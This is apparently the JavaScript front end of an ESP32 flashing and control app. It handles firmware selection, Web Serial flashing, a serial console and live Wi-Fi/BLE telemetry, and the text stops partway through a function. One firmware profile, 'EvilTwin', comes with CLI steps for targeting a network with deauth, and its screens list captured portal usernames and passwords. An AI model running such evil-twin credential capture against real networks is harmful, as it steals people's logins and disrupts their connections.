'use strict';

/* ============================================================
   GARUDA · ESP32 Control Center
   Built on the Maricha flasher engine (Web Serial + esptool-js)
   ============================================================ */

const byId = (id) => document.getElementById(id);
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

/* ---------------- generic UI helpers ---------------- */
function toast(msg) {
  const el = byId('toast');
  el.textContent = msg;
  el.classList.add('show');
  clearTimeout(toast._t);
  toast._t = setTimeout(() => el.classList.remove('show'), 2600);
}

const GAUGE_TICKS = 60;
const GAUGE_CIRC = 2 * Math.PI * 65;
const GAUGE_CARDINAL_INDICES = new Set([0, 15, 30, 45]);

function initTickGauge(groupId) {
  const group = byId(groupId);
  if (!group || group.childNodes.length) return;
  const cx = 70, cy = 70;
  for (let i = 0; i < GAUGE_TICKS; i++) {
    const angle = ((i / GAUGE_TICKS) * 360 - 90) * (Math.PI / 180);
    const isMajor = i % 5 === 0;
    const r1 = isMajor ? 49 : 52;
    const r2 = isMajor ? 60 : 59;
    const line = document.createElementNS('http://www.w3.org/2000/svg', 'line');
    line.setAttribute('x1', (cx + Math.cos(angle) * r1).toFixed(2));
    line.setAttribute('y1', (cy + Math.sin(angle) * r1).toFixed(2));
    line.setAttribute('x2', (cx + Math.cos(angle) * r2).toFixed(2));
    line.setAttribute('y2', (cy + Math.sin(angle) * r2).toFixed(2));
    line.setAttribute('data-tick', String(i));
    line.setAttribute('class', 'tg-tick');
    if (GAUGE_CARDINAL_INDICES.has(i)) {
      line.setAttribute('visibility', 'hidden');
    }
    group.appendChild(line);
  }
}

function updateTickGauge(prefix, pct, status) {
  const clamped = Math.max(0, Math.min(100, Math.round(Number(pct) || 0)));
  const gauge = byId(prefix + 'Gauge');
  const arc = byId(prefix + 'GaugeArc');
  const ticks = byId(prefix + 'GaugeTicks');
  const val = byId(prefix + 'GaugeVal');
  const state = byId(prefix + 'GaugeState');
  if (val) val.textContent = clamped + '%';
  if (arc) arc.style.strokeDashoffset = String(GAUGE_CIRC * (1 - clamped / 100));
  if (ticks) {
    const lit = Math.round((clamped / 100) * GAUGE_TICKS);
    const nodes = ticks.children;
    for (let i = 0; i < nodes.length; i++) {
      const node = nodes[i];
      if (GAUGE_CARDINAL_INDICES.has(i)) continue;
      const on = i < lit;
      node.classList.toggle('is-on', on);
      node.classList.toggle('is-head', on && i >= lit - 3 && clamped < 100);
    }
  }
  for (const mark of [0, 25, 50, 75]) {
    const numEl = byId(prefix + 'Num' + mark);
    if (numEl) numEl.classList.toggle('is-on', clamped > 0 && clamped >= mark);
  }
  const s = String(status || '').toLowerCase();
  const flashing = clamped > 0 && clamped < 100;
  const done = clamped >= 100 || s.includes('done') || s.includes('complete');
  if (gauge) {
    gauge.classList.toggle('is-flashing', flashing);
    gauge.classList.toggle('is-done', done);
  }
  if (state) {
    if (done) state.textContent = 'DONE';
    else if (s.includes('error') || s.includes('fail')) state.textContent = 'ERROR';
    else if (s.includes('erase')) state.textContent = 'ERASING';
    else if (s.includes('connect')) state.textContent = 'LINKING';
    else if (flashing) state.textContent = 'FLASHING';
    else state.textContent = 'READY';
  }
}

function setProgress(pct, status) {
  const p = Math.max(0, Math.min(100, pct));
  byId('progressBar').style.width = p + '%';
  byId('progressPercent').textContent = p + '%';
  if (status) byId('progressStatus').textContent = status;
  updateTickGauge('flash', p, status || byId('progressStatus').textContent);
}

function setConn(text, cls) {
  const el = byId('connectionStatus');
  if (!el) return;
  el.className = 'conn-pill' + (cls ? ' ' + cls : '');
  const clean = String(text).replace(/^●\s*/, '');
  el.innerHTML = '<span class="dot"></span>';
  el.appendChild(document.createTextNode(clean));
}

function setDeviceBadge(text, on) {
  const el = byId('deviceBadge');
  const label = byId('deviceBadgeText');
  if (el) el.classList.toggle('on', !!on);
  if (label) label.textContent = String(text).replace(/^●\s*/, '');
}

/* ---------------- theme ---------------- */
const THEME_KEY = 'garuda.theme';

function applyTheme(theme) {
  document.documentElement.setAttribute('data-theme', theme);
  const use = byId('themeIcon');
  if (use) use.setAttribute('href', theme === 'light' ? '#i-sun' : '#i-moon');
  const meta = document.querySelector('meta[name="theme-color"]');
  if (meta) meta.setAttribute('content', theme === 'light' ? '#f1eee6' : '#0b0b0c');
}

function toggleTheme() {
  const next = document.documentElement.getAttribute('data-theme') === 'light' ? 'dark' : 'light';
  applyTheme(next);
  try { localStorage.setItem(THEME_KEY, next); } catch (e) { /* private mode */ }
}

function flashLog(msg) {
  const el = byId('flashLog');
  el.textContent += '\n' + msg;
  el.scrollTop = el.scrollHeight;
}
function clearFlashLog() { byId('flashLog').textContent = 'Ready.'; }

/* ---------------- navigation ---------------- */
const VIEW_META = {
  flash:     { title: 'Flash firmware', sub: 'Write firmware over USB. No toolchain.' },
  console:   { title: 'Serial console', sub: 'Device CLI over USB serial' },
  live:      { title: 'Live control', sub: 'Telemetry, LED/GPIO, Wi-Fi and BLE' },
  customize: { title: 'Customize', sub: 'BLE identity, broadcast mode, Wi-Fi AP' },
  payloads:  { title: 'Payloads', sub: 'Write, import and run scripts' },
  library:   { title: 'Library', sub: 'Bundled builds and compatibility' },
  ideas:     { title: 'Guide', sub: 'What this board can do, and what controls it' },
};

function nav(view) {
  document.querySelectorAll('.nav-item').forEach((b) => b.classList.toggle('active', b.dataset.view === view));
  document.querySelectorAll('.view').forEach((v) => v.classList.toggle('active', v.id === 'view-' + view));
  const meta = VIEW_META[view];
  if (meta) { byId('viewTitle').textContent = meta.title; byId('viewSub').textContent = meta.sub; }
  window.scrollTo({ top: 0, behavior: 'smooth' });
}

/* ============================================================
   FIRMWARE
   ============================================================ */
const CHIP_OFFSETS = {
  'esp32-wroom-32u': { boot: 0x1000, part: 0x8000, app: 0x10000 },
  'esp32-s3':        { boot: 0x0000, part: 0x8000, app: 0x10000 },
  'esp32-c5':        { boot: 0x2000, part: 0x8000, app: 0x10000 },
};

function fwRegistry() {
  return window.GARUDA_FIRMWARE || window.MARICHA_FIRMWARE || {};
}

function updateOffsets() {
  const chip = byId('chipSelect').value;
  const consoleSelect = byId('consoleSelect');
  if (chip === 'esp32-wroom-32u') {
    consoleSelect.value = 'uart';
    if (consoleSelect.options[1]) consoleSelect.options[1].disabled = true;
  } else if (consoleSelect.options[1]) {
    consoleSelect.options[1].disabled = false;
  }
  const off = CHIP_OFFSETS[chip] || CHIP_OFFSETS['esp32-wroom-32u'];
  byId('offsetBox').textContent =
    `Offsets → bootloader 0x${off.boot.toString(16).toUpperCase()} · partition table 0x${off.part.toString(16).toUpperCase()} · app 0x${off.app.toString(16).toUpperCase()}`;
}

function toggleSourceMode() {
  byId('customFileBox').style.display = byId('sourceSelect').value === 'custom' ? 'block' : 'none';
}

function useFirmware(chip, consoleType, profile) {
  byId('chipSelect').value = chip;
  updateOffsets();
  byId('consoleSelect').value = consoleType;
  byId('sourceSelect').value = profile || 'garuda';
  toggleSourceMode();
  nav('flash');
  toast(`Selected ${chip} · ${consoleType}`);
}

/* ---------------- esptool loader ---------------- */
async function getEsptool() {
  if (window.esptooljs && window.esptooljs.ESPLoader && window.esptooljs.Transport) return window.esptooljs;
  if (window.ESPLoader && window.Transport) return { ESPLoader: window.ESPLoader, Transport: window.Transport };
  for (const url of [
    'https://unpkg.com/esptool-js@0.5.4/bundle.js',
    'https://cdn.jsdelivr.net/npm/esptool-js@0.5.4/bundle.js',
  ]) {
    try {
      const mod = await import(url);
      if (mod && mod.ESPLoader && mod.Transport) return mod;
    } catch (e) { /* try next */ }
  }
  throw new Error("esptool-js not loaded. Make sure 'esptool-bundle.js' sits next to studio.html.");
}

function loadScriptAsync(src) {
  return new Promise((resolve, reject) => {
    const s = document.createElement('script');
    s.src = src;
    s.onload = () => resolve();
    s.onerror = () => reject(new Error('Failed to load ' + src));
    document.head.appendChild(s);
  });
}

/* firmware profiles: which image to write for a given chip */
const FW_PROFILES = {
  garuda:  { label: 'Garuda',  prefix: '' },
  maricha: { label: 'Maricha', prefix: 'maricha_' },
  suite:   { label: 'Garuda Suite', prefix: 'garuda-suite_' },
  portal:  { label: 'Garuda Open-Wi-Fi demo', prefix: 'garuda-portal_' },
  eviltwin:{ label: 'EvilTwin', prefix: 'garuda-eviltwin_' },
};

function fwKey(profile, chip, consoleType) {
  // Classic ESP32 "Garuda" is the same image as the Suite build; keep one bundle.
  if (profile === 'garuda' && chip === 'esp32-wroom-32u') {
    return `garuda-suite_${chip}_${consoleType}`;
  }
  const p = FW_PROFILES[profile] ? FW_PROFILES[profile].prefix : '';
  return `${p}${chip}_${consoleType}`;
}

async function getFirmwareData(profile, chip, consoleType) {
  const key = fwKey(profile, chip, consoleType);
  const reg = fwRegistry();

  if (reg[key]) {
    flashLog(`[LOAD] Using pre-loaded package for ${key}`);
    const fw = reg[key];
    return { boot: atob(fw.bootloader), part: atob(fw.partitionTable), app: atob(fw.app) };
  }

  for (const sc of [`firmware/${key}.js`, `../firmware/${key}.js`]) {
    try {
      flashLog(`[LOAD] Loading ${sc}…`);
      await loadScriptAsync(sc);
      const fw = fwRegistry()[key];
      if (fw) {
        flashLog(`[LOAD] Loaded ${sc}`);
        return { boot: atob(fw.bootloader), part: atob(fw.partitionTable), app: atob(fw.app) };
      }
    } catch (e) { /* try next */ }
  }

  // binary fallback: firmware/<prefix dir>/<chip>/<console>/
  const dir = profile === 'maricha' ? 'firmware/maricha/' : 'firmware/';
  for (const bp of [`${dir}${chip}/${consoleType}/`, `../${dir}${chip}/${consoleType}/`]) {
    try {
      const boot = await fetchBinaryString(bp + 'bootloader.bin');
      const part = await fetchBinaryString(bp + 'partition-table.bin');
      const app = await fetchBinaryString(bp + 'app.bin');
      return { boot, part, app };
    } catch (e) { /* try next */ }
  }

  const meta = FW_PROFILES[profile] || FW_PROFILES.garuda;
  const hint = profile === 'maricha'
    ? 'Maricha only ships a classic ESP32 / UART build.'
    : profile === 'portal'
      ? 'Build it with build_bundles.ps1 (env garuda-portal), then reload this page.'
      : profile === 'eviltwin'
        ? 'Build it with build_bundles.ps1 (env garuda-eviltwin), then reload this page.'
        : (profile === 'suite' || profile === 'garuda')
          ? 'The Garuda Suite/Garuda builds target the classic ESP32 (WROOM-32/32U) over UART.'
          : `Keep 'firmware/${chip}-${consoleType}.js' beside studio.html, or use a custom .bin.`;
  throw new Error(`${meta.label} firmware is not available for ${chip} (${consoleType}). ` + hint);
}

async function fetchBinaryString(url) {
  const res = await fetch(url);
  if (!res.ok) throw new Error(`HTTP ${res.status} for ${url}`);
  return readFileAsBinaryString(await res.blob());
}

function readFileAsBinaryString(file) {
  return new Promise((resolve, reject) => {
    const r = new FileReader();
    r.onload = () => resolve(r.result);
    r.onerror = reject;
    r.readAsBinaryString(file);
  });
}


/* common Web Serial failure: garbled stub replies at high baud rates */
function flashErrorHint(msg) {
  if (/Invalid head of packet|serial noise|corruption|Failed to connect|Timed out waiting/i.test(msg || '')) {
    return 'Hint: this is usually a flaky baud rate or USB cable. Hold BOOT, tap RESET, release BOOT, then retry at 115200 baud (or 230400). A short, good-quality cable also helps.';
  }
  return '';
}

/* ---------------- flash flow ---------------- */
let activePort = null;
let transportInstance = null;
let esptoolInstance = null;
let pendingFlashParams = null;

async function startFlashing() {
  if (monitorConnected) { toast('Disconnect the Serial Console first'); return; }
  const chip = byId('chipSelect').value;
  const consoleType = byId('consoleSelect').value;
  const baud = parseInt(byId('baudSelect').value, 10);
  const erase = byId('eraseCheck').checked;
  const profile = byId('sourceSelect').value;
  const isCustom = profile === 'custom';
  const offsets = CHIP_OFFSETS[chip];

  clearFlashLog();
  flashLog(`[INIT] Target: ${chip.toUpperCase()} · Console: ${consoleType.toUpperCase()} · Baud: ${baud}`);
  setProgress(5, 'Initializing esptool engine…');

  try {
    const { ESPLoader, Transport } = await getEsptool();
    const port = await ensurePort();
    if (!port) { setProgress(0, 'No port selected'); return; }
    activePort = port;
    setConn('● Connecting…', 'busy');
    byId('flashBtn').disabled = true;
    byId('disconnectBtn').disabled = false;

    transportInstance = new Transport(port);
    esptoolInstance = new ESPLoader({
      transport: transportInstance,
      baudrate: baud,
      terminal: { clean: () => {}, writeLine: (d) => flashLog(d), write: (d) => flashLog(d) },
    });

    flashLog('[CONNECT] Synchronizing with chip bootloader…');
    const chipDesc = await esptoolInstance.main();
    flashLog(`[DETECT] Chip: ${chipDesc || chip}`);
    setConn('● Connected: ' + chipDesc, 'ok');

    let macAddr = '--';
    try {
      if (esptoolInstance.chip && esptoolInstance.chip.readMac) {
        macAddr = await esptoolInstance.chip.readMac(esptoolInstance);
        flashLog(`[INFO] MAC: ${macAddr}`);
      }
    } catch (e) { /* optional */ }

    setProgress(15, 'Preparing binary files…');
    let bootData, partData, appData;
    if (isCustom) {
      const b = byId('customBoot').files[0], p = byId('customPart').files[0], a = byId('customApp').files[0];
      if (!b || !p || !a) throw new Error('Select bootloader, partition table and app .bin files.');
      flashLog('[LOAD] Reading custom files…');
      bootData = await readFileAsBinaryString(b);
      partData = await readFileAsBinaryString(p);
      appData = await readFileAsBinaryString(a);
    } else {
      const fw = await getFirmwareData(profile, chip, consoleType);
      bootData = fw.boot; partData = fw.part; appData = fw.app;
    }

    flashLog(`[READY] boot ${bootData.length} B · part ${partData.length} B · app ${appData.length} B`);
    pendingFlashParams = { profile, chip, consoleType, baud, erase, offsets, bootData, partData, appData, chipDesc, macAddr };
    showConfirmModal(pendingFlashParams);
  } catch (err) {
    flashLog('❌ ERROR: ' + err.message);
    const hint = flashErrorHint(err.message);
    if (hint) flashLog(hint);
    setProgress(0, 'Failed: ' + err.message);
    setConn('● Error', 'err');
    byId('flashBtn').disabled = false;
  }
}

function showConfirmModal(p) {
  byId('mDetectedChip').textContent = p.chipDesc || 'unknown';
  byId('mMacAddr').textContent = p.macAddr || 'not available';
  const profNames = {
    garuda: 'Garuda', maricha: 'Maricha', suite: 'Garuda Suite',
    portal: 'Garuda Open-Wi-Fi demo',
    eviltwin: 'EvilTwin (authorized lab)', custom: 'Custom .bin',
  };
  const prof = profNames[p.profile] || 'Custom .bin';
  byId('mTargetChip').textContent = `${prof} · ${p.chip}`;
  byId('mConsoleType').textContent = p.consoleType.toUpperCase();
  byId('mBaudRate').textContent = p.baud.toLocaleString() + ' baud';
  byId('mEraseOption').textContent = p.erase ? '⚠ Full erase (clean install)' : 'Standard (keep settings)';
  byId('mOffsetsBox').innerHTML =
    `• Bootloader: 0x${p.offsets.boot.toString(16).toUpperCase()} (${(p.bootData.length / 1024).toFixed(1)} KB)<br>` +
    `• Partition table: 0x${p.offsets.part.toString(16).toUpperCase()} (${(p.partData.length / 1024).toFixed(1)} KB)<br>` +
    `• Application: 0x${p.offsets.app.toString(16).toUpperCase()} (${(p.appData.length / 1024).toFixed(1)} KB)`;

  const det = (p.chipDesc || '').toUpperCase();
  let mismatch = false;
  if (det.includes('ESP32-S3') && !p.chip.includes('s3')) mismatch = true;
  if (det.includes('ESP32-C5') && !p.chip.includes('c5')) mismatch = true;
  if (det.includes('ESP32 ') && !p.chip.includes('wroom') && !det.includes('S3') && !det.includes('C5')) mismatch = true;

  if (mismatch) {
    byId('modalMismatchWarning').style.display = 'block';
    byId('mismatchText').textContent =
      `Connected board is "${p.chipDesc}" but you selected "${p.chip.toUpperCase()}" firmware. Flashing the wrong architecture will brick the boot.`;
  } else {
    byId('modalMismatchWarning').style.display = 'none';
  }

  byId('confirmModal').style.display = 'flex';
  setProgress(15, 'Waiting for confirmation…');
  flashLog('[PAUSE] Review the popup, then confirm or cancel.');
}

async function cancelFlashing() {
  byId('confirmModal').style.display = 'none';
  flashLog('[CANCEL] Cancelled by user.');
  setProgress(0, 'Cancelled');
  pendingFlashParams = null;
  await disconnectDevice();
}

async function proceedFlashing() {
  byId('confirmModal').style.display = 'none';
  if (!pendingFlashParams || !esptoolInstance) return;
  const p = pendingFlashParams;
  try {
    const fileArray = [
      { data: p.bootData, address: p.offsets.boot },
      { data: p.partData, address: p.offsets.part },
      { data: p.appData, address: p.offsets.app },
    ];
    if (p.erase) { flashLog('[ERASE] Erasing full flash…'); setProgress(20, 'Erasing flash…'); }

    flashLog('[FLASH] Writing firmware…');
    await esptoolInstance.writeFlash({
      fileArray,
      flashSize: 'keep',
      flashMode: 'keep',
      flashFreq: 'keep',
      eraseAll: p.erase,
      compress: true,
      reportProgress: (fileIndex, written, total) => {
        const weights = [0.1, 0.05, 0.85];
        const base = fileIndex === 0 ? 25 : fileIndex === 1 ? 35 : 40;
        const pct = base + Math.floor((written / total) * (weights[fileIndex] * 60));
        setProgress(Math.min(99, pct), `Writing part ${fileIndex + 1}/3 (${Math.floor((written / total) * 100)}%)…`);
      },
    });

    flashLog('[DONE] Resetting into application mode…');
    await esptoolInstance.after();
    await transportInstance.disconnect();
    activePort = null;

    setProgress(100, 'Flash successful 🎉');
    flashLog('====================================================');
    flashLog('✅ SUCCESS! Garuda firmware flashed.');
    flashLog('The board reboots and broadcasts its Wi-Fi AP.');
    if (p.profile === 'suite' || (p.profile === 'garuda' && p.chip === 'esp32-wroom-32u')) {
      flashLog('Default AP password: garuda1234 · dashboard: http://192.168.4.1');
      flashLog('Open the Live tab for telemetry, LED/GPIO and Wi-Fi / BLE scans.');
    } else if (p.profile === 'portal') {
      flashLog('Open AP: Free-WiFi-Setup · portal: http://192.168.4.1');
      flashLog('Masked portal entries (network + password length) appear in the Live tab.');
    } else if (p.profile === 'eviltwin') {
      flashLog('EvilTwin flashed — authorized testing only.');
      flashLog('Setup AP: EvilTwin-Setup (open) · dashboard: http://192.168.4.1/admin');
      flashLog('Serial CLI: scan · target <index|SSID> · pass <key> · eviltwin start');
      flashLog('Captured portal logins appear in the Live tab and at /admin.');
    } else {
      flashLog('Default AP password: 12345678 · dashboard: http://192.168.4.1');
      flashLog('Tip: open Serial Console and run: name Garuda');
    }
    flashLog('====================================================');
    setConn('● Flashed successfully', 'ok');
  } catch (err) {
    flashLog('❌ ERROR: ' + err.message);
    const hint = flashErrorHint(err.message);
    if (hint) flashLog(hint);
    setProgress(0, 'Failed: ' + err.message);
    setConn('● Error', 'err');
  } finally {
    byId('flashBtn').disabled = false;
    pendingFlashParams = null;
  }
}

async function disconnectDevice() {
  if (transportInstance) { try { await transportInstance.disconnect(); } catch (e) {} }
  if (activePort) { try { await activePort.close(); } catch (e) {} }
  activePort = null;
  transportInstance = null;
  esptoolInstance = null;
  setConn('● Disconnected');
  setDeviceBadge('● No device connected', false);
  byId('flashBtn').disabled = false;
  byId('disconnectBtn').disabled = true;
  flashLog('[DISCONNECT] Device released.');
}

/* ============================================================
   SERIAL PORTS (shared by flasher + console)
   A visible selector in the top bar; the browser only exposes
   ports the user has already granted, so "Add" opens the
   system chooser.
   ============================================================ */
let chosenPort = null;
let knownPorts = [];

function portLabel(p, i) {
  const info = (p.getInfo && p.getInfo()) || {};
  const vid = info.usbVendorId ? info.usbVendorId.toString(16).padStart(4, '0').toUpperCase() : null;
  const pid = info.usbProductId ? info.usbProductId.toString(16).padStart(4, '0').toUpperCase() : null;
  const usb = vid ? `VID:${vid} PID:${pid}` : 'no USB info';
  return `Port ${i + 1} · ${usb}`;
}

async function refreshPorts() {
  const sel = byId('portSelect');
  if (!sel) return;
  if (!navigator.serial) {
    sel.innerHTML = '<option>Web Serial unavailable</option>';
    sel.disabled = true;
    return;
  }
  try { knownPorts = await navigator.serial.getPorts(); } catch (e) { knownPorts = []; }

  // keep the current port selected if it is still present
  const keepIdx = chosenPort ? knownPorts.indexOf(chosenPort) : -1;
  sel.innerHTML = '';
  if (!knownPorts.length) {
    sel.innerHTML = '<option value="-1">No port allowed — click +</option>';
    chosenPort = null;
    return;
  }
  knownPorts.forEach((p, i) => {
    const o = document.createElement('option');
    o.value = String(i);
    o.textContent = portLabel(p, i);
    sel.appendChild(o);
  });
  const idx = keepIdx >= 0 ? keepIdx : 0;
  sel.value = String(idx);
  chosenPort = knownPorts[idx];
}

function onPortSelect() {
  const sel = byId('portSelect');
  const i = parseInt(sel.value, 10);
  chosenPort = Number.isInteger(i) && knownPorts[i] ? knownPorts[i] : null;
}

async function addPort() {
  if (!navigator.serial) { toast('Web Serial is not available in this browser'); return; }
  try {
    chosenPort = await navigator.serial.requestPort();
    await refreshPorts();
    // requestPort may return a port that getPorts() now includes; reselect it
    if (chosenPort) {
      const i = knownPorts.indexOf(chosenPort);
      if (i >= 0) byId('portSelect').value = String(i);
    }
    toast('Port added');
  } catch (e) {
    /* chooser cancelled */
  }
}

/* port used by the flasher and console; prompts if none selected */
async function ensurePort() {
  if (!navigator.serial) { toast('Web Serial is not available in this browser'); return null; }
  if (chosenPort) return chosenPort;
  await refreshPorts();
  if (chosenPort) return chosenPort;
  try {
    chosenPort = await navigator.serial.requestPort();
    await refreshPorts();
    return chosenPort;
  } catch (e) {
    return null;
  }
}

/* ============================================================
   SERIAL CONSOLE
   ============================================================ */
let monitorConnected = false;
let monitorPort = null;
let reader = null;
let writer = null;

function monAppend(text) {
  const el = byId('monitorLog');
  el.textContent += text;
  el.scrollTop = el.scrollHeight;
}

async function toggleMonitor() {
  const btn = byId('monitorConnectBtn');

  if (monitorConnected) {
    monitorConnected = false;
    try {
      if (reader) { await reader.cancel(); reader.releaseLock(); }
      if (writer) { writer.releaseLock(); }
      if (monitorPort) { await monitorPort.close(); }
    } catch (e) { /* already closed */ }
    reader = writer = monitorPort = null;
    serialLineBuf = '';
    btn.textContent = 'Connect';
    btn.classList.remove('btn-danger');
    btn.classList.add('btn-primary');
    monAppend('\n[GARUDA] Disconnected.\n');
    setDeviceBadge('● No device connected', false);
    setLiveTilesConnected(false);
    return;
  }

  if (transportInstance) { toast('Finish or cancel the flashing session first'); return; }

  try {
    const baud = parseInt(byId('monitorBaud').value, 10);
    const port = await ensurePort();
    if (!port) return;
    await port.open({ baudRate: baud });
    monitorPort = port;
    monitorConnected = true;
    btn.textContent = 'Disconnect';
    btn.classList.remove('btn-primary');
    btn.classList.add('btn-danger');
    monAppend(`\n[GARUDA] Connected at ${baud} baud. Press Enter or type 'menu'.\n\n`);
    setDeviceBadge('● Serial connected', true);
    setLiveTilesConnected(true);
    setConn('● Serial connected', 'ok');

    const decoder = new TextDecoderStream();
    port.readable.pipeTo(decoder.writable).catch(() => {});
    reader = decoder.readable.getReader();

    const encoder = new TextEncoderStream();
    encoder.readable.pipeTo(port.writable).catch(() => {});
    writer = encoder.writable.getWriter();

    readLoop();
    setTimeout(() => {
      if (!monitorConnected) return;
      writeLine('json status').catch(() => {});
      writeLine('json entries').catch(() => {});   // guestbook build answers; others ignore
    }, 500);
  } catch (err) {
    monAppend(`\n[ERROR] ${err.message}\n`);
    toast('Could not open serial port');
  }
}

let serialLineBuf = '';

async function readLoop() {
  try {
    while (monitorConnected && reader) {
      const { value, done } = await reader.read();
      if (done) break;
      if (!value) continue;
      serialLineBuf += value;
      const lines = serialLineBuf.split(/\r?\n/);
      serialLineBuf = lines.pop() || '';
      let visible = '';
      for (const line of lines) {
        if (handleSerialLine(line)) continue;   // JSON telemetry is shown in the Live tab
        parseStatusLine(line);
        parseWifiLine(line);
        visible += line + '\n';
      }
      if (visible) monAppend(visible);
    }
  } catch (err) {
    if (monitorConnected) monAppend(`\n[READ ERROR] ${err.message}\n`);
  }
}

/* ============================================================
   LIVE CONTROL (Garuda Suite JSON protocol)
   json status · json wifi · json ble · led <mode> · gpio <pin> <act>
   ============================================================ */

function formatUptime(sec) {
  if (sec == null || isNaN(sec)) return '—';
  sec = Math.max(0, Math.floor(sec));
  const h = Math.floor(sec / 3600);
  const m = Math.floor((sec % 3600) / 60);
  const s = sec % 60;
  return h ? `${h}h ${m}m` : m ? `${m}m ${s}s` : `${s}s`;
}

function setPill(id, text) {
  const el = byId(id);
  if (el) el.textContent = text;
}

function liveLog(msg) {
  const el = byId('liveJsonLog');
  if (!el) return;
  el.textContent += '\n' + msg;
  el.scrollTop = el.scrollHeight;
}

function setLiveTilesConnected(on) {
  document.querySelectorAll('#view-live .tile').forEach((tile) => {
    tile.disabled = !on;
    if (!on) tile.classList.remove('busy');
  });
}

function setLiveLedActive(name) {
  const map = { 0: 'off', 1: 'on', 2: 'slow', 3: 'fast', 4: 'pulse' };
  const mode = typeof name === 'number' ? map[name] : name;
  document.querySelectorAll('#liveLedBtns [data-led]').forEach((b) => {
    b.setAttribute('aria-checked', String(b.dataset.led === mode));
  });
}

function parseTelemetryJson(d) {
  const set = (id, v) => { const el = byId(id); if (el) el.textContent = v; };
  set('lvChip', `${d.chip || '—'}${d.rev != null ? ' r' + d.rev : ''}`);
  set('lvHeap', d.freeHeap != null ? `${(d.freeHeap / 1024).toFixed(1)} KB` : '—');
  set('lvUptime', formatUptime(d.uptimeSec));
  set('lvAp', d.apSsid || '—');
  set('lvClients', d.stations != null ? String(d.stations) : '—');
  set('lvLed', d.ledName || '—');
  setLiveLedActive(d.ledName);
  liveLog(`telemetry · ${d.app || 'device'} · ${d.chip || '?'} · heap ${d.freeHeap != null ? Math.round(d.freeHeap / 1024) + ' KB' : '?'}`);
}

function parseWifiJson(d) {
  const bars = byId('liveWifiBars');
  const rows = byId('liveWifiRows');
  const channels = Array.isArray(d.channels) ? d.channels : [];
  const max = Math.max(1, ...channels);
  if (bars) {
    bars.innerHTML = channels.map((c, i) =>
      `<div class="bcol"><div class="bar" style="height:${Math.max(3, Math.round((c / max) * 100))}%" title="${c} AP${c === 1 ? '' : 's'} on channel ${i + 1}"></div><div class="blbl">${i + 1}</div></div>`
    ).join('');
  }
  const nets = (d.networks || []).slice().sort((a, b) => b.rssi - a.rssi);
  if (rows) {
    rows.innerHTML = nets.map((n) =>
      `<tr><td>${escapeHtml(n.ssid || '(hidden)')}</td><td class="num">${n.ch}</td><td class="num">${n.rssi} dBm</td><td>${escapeHtml(n.enc || '')}</td></tr>`
    ).join('') || '<tr><td colspan="4" class="empty">No networks found.</td></tr>';
  }
  liveLog(`wi-fi scan · ${nets.length} network(s)`);
}

function parseBleJson(d) {
  const rows = byId('liveBleRows');
  const devs = (d.devices || []).slice().sort((a, b) => b.rssi - a.rssi);
  if (rows) {
    rows.innerHTML = devs.map((x) =>
      `<tr><td>${escapeHtml(x.name || '(unnamed)')}</td><td class="num">${escapeHtml(x.addr || '')}</td><td class="num">${x.rssi} dBm</td></tr>`
    ).join('') || '<tr><td colspan="3" class="empty">No BLE devices found.</td></tr>';
  }
  liveLog(`ble scan · ${devs.length} device(s)`);
}

/* guestbook build: full entry list pushed by the portal on each submit */
function parseEntriesJson(d) {
  const rows = byId('livePortalRows');
  const list = (d.entries || []).slice().reverse();
  if (rows) {
    rows.innerHTML = list.length ? list.map((e) =>
      `<tr><td>${escapeHtml(e.text || '')}</td><td class="num">${escapeHtml(e.ip || '—')}</td><td class="num">${e.ms != null ? formatUptime(Math.floor(e.ms / 1000)) : '—'}</td></tr>`
    ).join('') : '<tr><td colspan="3" class="empty">No entries yet.</td></tr>';
    const countEl = byId('livePortalCount');
    if (countEl) countEl.textContent = `${list.length} entr${list.length === 1 ? 'y' : 'ies'}`;
  }
  liveLog(`portal · ${list.length} demo entr${list.length === 1 ? 'y' : 'ies'} on device`);
}

/* legacy masked demo: network name + password length only */
function parsePortalJson(d) {
  const rows = byId('livePortalRows');
  if (rows) {
    if (rows.querySelector('td.empty')) rows.innerHTML = '';
    const ssid = d.ssid ? escapeHtml(d.ssid) : '(empty)';
    const pw = d.pwlen > 0 ? `${d.pwlen} chars · discarded` : 'none';
    const t = d.ms != null ? formatUptime(Math.floor(d.ms / 1000)) : '—';
    const tr = document.createElement('tr');
    tr.innerHTML = `<td>${ssid}</td><td class="num">${pw}</td><td class="num">${t}</td>`;
    rows.prepend(tr);
    while (rows.children.length > 20) rows.removeChild(rows.lastElementChild);
    const n = rows.children.length;
    const countEl = byId('livePortalCount');
    if (countEl) countEl.textContent = `${n} entr${n === 1 ? 'y' : 'ies'}`;
  }
  liveLog(`portal · ${d.ssid || '(no network name)'} · password ${d.pwlen > 0 ? d.pwlen + ' chars (discarded)' : 'empty'}`);
}

/* EvilTwin build: status + captured portal logins */
function parseEvilTwinStatus(d) {
  const modeEl = byId('liveEvilMode');
  if (modeEl) modeEl.textContent = d.mode === 'eviltwin' ? 'EvilTwin active' : 'setup';
  const tgtEl = byId('liveEvilTarget');
  if (tgtEl) {
    tgtEl.textContent = d.mode === 'eviltwin'
      ? `${d.target || '—'} · ch ${d.channel != null ? d.channel : '?'} · deauth ${d.deauth ? 'on' : 'off'}`
      : (d.target ? `saved target: ${d.target}` : 'no target');
  }
  const cnt = byId('liveEvilCount');
  if (cnt && d.entries != null) cnt.textContent = `${d.entries} capture${d.entries === 1 ? '' : 's'}`;
  liveLog(`eviltwin · ${d.mode || '?'} · ${d.target || 'no target'}${d.channel != null ? ' · ch ' + d.channel : ''} · deauth ${d.deauth ? 'on' : 'off'} · ${d.entries != null ? d.entries + ' capture(s)' : '?'}`);
}

function parseEvilTwinEntries(d) {
  const rows = byId('liveEvilRows');
  const list = (d.entries || []).slice().reverse();
  if (rows) {
    rows.innerHTML = list.length ? list.map((e) =>
      `<tr><td>${escapeHtml(e.user || '')}</td><td>${escapeHtml(e.pass || '')}</td><td class="num">${escapeHtml(e.ip || '—')}</td><td class="num">${e.ms != null ? formatUptime(Math.floor(e.ms / 1000)) : '—'}</td></tr>`
    ).join('') : '<tr><td colspan="4" class="empty">No captures yet.</td></tr>';
  }
  const countEl = byId('liveEvilCount');
  if (countEl) countEl.textContent = `${list.length} capture${list.length === 1 ? '' : 's'}`;
  liveLog(`eviltwin · ${list.length} capture(s) on device`);
}

/* returns true when the line was consumed as JSON telemetry */
function handleSerialLine(line) {
  if (line.startsWith('JSON_STATUS:')) {
    try { parseTelemetryJson(JSON.parse(line.slice(12))); } catch (e) { liveLog('bad JSON_STATUS'); }
    return true;
  }
